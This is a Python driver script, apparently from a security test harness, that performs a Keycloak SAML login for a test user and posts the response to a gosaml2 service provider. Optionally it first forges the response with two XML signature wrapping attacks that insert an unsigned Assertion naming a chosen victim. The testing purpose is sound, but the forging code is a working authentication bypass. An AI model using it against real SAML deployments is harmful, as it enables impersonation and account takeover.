"""Browser-like driver for the runDrec gosaml2 cases. SP-initiated login through the MSC Logger proxy, Keycloak
login with the test user, then the (optionally transformed) SAMLResponse is posted to the SP ACS, then /app read.
Transforms (fixed in advance, identical for both releases of a case):
  none   post the Response as issued by Keycloak (conforming runs)
  multi  two-Assertion XSW (crewjam-style): keep the genuine signed Assertion first, add an unsigned forged copy
         with the Subject NameID set to VICTIM.
  wrap   signature-wrapping: keep the genuine signed Assertion as a hidden child of a new <Extensions> element on
         the Response; add a forged, unsigned Assertion (copy, new ID, Subject=VICTIM) as the Response's Assertion.
Usage: driver.py --proxy URL --sp URL --login /login --acs /acs --app /app --transform none|multi|wrap [VICTIM]
Prints the HTTP steps and a final 'outcome:' line. The SAMLResponse is not written to disk."""
import base64, html, os, re, sys, urllib.parse, uuid
from xml.dom import minidom
import requests
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import lib as L
A, DS = 'urn:oasis:names:tc:SAML:2.0:assertion', 'http://www.w3.org/2000/09/xmldsig#'
P = 'urn:oasis:names:tc:SAML:2.0:protocol'
a = sys.argv[1:]
def opt(n, d=None): return a[a.index(n) + 1] if n in a else d
SP, LOGIN, ACS, APP = opt('--sp'), opt('--login'), opt('--acs'), opt('--app')
T = opt('--transform', 'none'); VICTIM = a[-1] if T in ('multi', 'wrap') else None
ENV = L.read_secrets()
s = requests.Session(); s.proxies = {'http': opt('--proxy')}; s.headers['User-Agent'] = 'Mozilla/5.0 (msc-runDrec driver)'


def follow(url, data=None, hops=10):
    r = None
    for _ in range(hops):
        for c in s.cookies: c.secure = False
        r = s.request('POST' if data is not None else 'GET', url, data=data, allow_redirects=False, timeout=30); data = None
        print(f'  {r.status_code} {urllib.parse.urlparse(url).path}')
        loc = r.headers.get('Location')
        if not loc: return r, url
        url = urllib.parse.urljoin(url, loc)
    return r, url


def fields(body):
    return {m.group(1): html.unescape(m.group(2)) for m in re.finditer(r'<input[^>]*name="([^"]+)"[^>]*value="([^"]*)"', body, re.I)}


def _assertions(resp):
    return [n for n in resp.childNodes if n.nodeType == 1 and n.namespaceURI == A and n.localName == 'Assertion']


def _forge(gen, d, victim):
    forged = gen.cloneNode(True)
    for n in [c for c in forged.childNodes if c.nodeType == 1 and c.namespaceURI == DS and c.localName == 'Signature']:
        forged.removeChild(n)
    forged.setAttribute('ID', '_' + uuid.uuid4().hex)
    for el in forged.getElementsByTagNameNS(A, 'NameID'):
        for c in list(el.childNodes): el.removeChild(c)
        el.appendChild(d.createTextNode(victim))
    return forged


def multi(xml, victim):
    d = minidom.parseString(xml); resp = d.documentElement
    for n in [c for c in resp.childNodes if c.nodeType == 1 and c.namespaceURI == DS and c.localName == 'Signature']:
        resp.removeChild(n)
    gen = _assertions(resp)[0]
    forged = _forge(gen, d, victim)
    resp.insertBefore(forged, gen.nextSibling)
    return d.toxml()


def wrap(xml, victim):
    d = minidom.parseString(xml); resp = d.documentElement
    for n in [c for c in resp.childNodes if c.nodeType == 1 and c.namespaceURI == DS and c.localName == 'Signature']:
        resp.removeChild(n)
    gen = _assertions(resp)[0]
    forged = _forge(gen, d, victim)
    # hide the genuine signed Assertion inside a new Response-level Extensions wrapper, keep its signature intact
    ext = d.createElementNS(P, 'samlp:Extensions')
    resp.removeChild(gen)
    ext.appendChild(gen)
    resp.insertBefore(ext, resp.firstChild)
    resp.appendChild(forged)
    return d.toxml()


r, url = follow(SP + LOGIN)
m = re.search(r'<form[^>]*id="kc-form-login"[^>]*action="([^"]*)"', r.text)
assert m, 'Keycloak login form not reached'
r, url = follow(html.unescape(m.group(1)), {'username': ENV['TEST_USER'], 'password': ENV['TEST_USER_PASSWORD'], 'credentialId': ''})
form = fields(r.text)
assert 'SAMLResponse' in form, 'no SAMLResponse from the IdP'
if T != 'none':
    raw = base64.b64decode(form['SAMLResponse']).decode()
    form['SAMLResponse'] = base64.b64encode({'multi': multi, 'wrap': wrap}[T](raw, VICTIM).encode()).decode()
r, url = follow(SP + ACS, form)
print('outcome:', r.status_code, urllib.parse.urlparse(url).path, re.sub(r'\s+', ' ', r.text)[:200])
